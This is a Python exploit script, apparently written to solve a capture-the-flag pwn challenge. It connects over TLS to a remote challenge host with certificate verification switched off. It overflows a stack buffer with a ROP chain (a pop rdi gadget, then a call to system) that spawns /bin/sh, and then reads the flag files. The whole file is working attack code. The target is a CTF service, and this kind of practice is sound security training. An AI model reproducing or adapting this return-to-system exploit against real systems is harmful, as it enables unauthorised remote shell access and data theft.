#!/usr/bin/env python3
# final2 远程打靶 —— 宿主机直连（标准库），ret 到 call system 对齐
import socket, ssl, time, struct, sys

host = "pnpeaeja2hse7kfu7cu7ax5u2m.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

POP_RDI  = 0x400823
CALL_SYS = 0x4006f4
COMMAND  = 0x601079

def p64(x): return struct.pack("<Q", x)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

payload = b'A' * 16 + b'B' * 8 + p64(POP_RDI) + p64(COMMAND) + p64(CALL_SYS)
assert len(payload) == 0x30
# scanf("%s") 读 /bin/sh 进 command，read(0,buf,0x30) 读 payload
s.sendall(b'/bin/sh\n' + payload)
time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
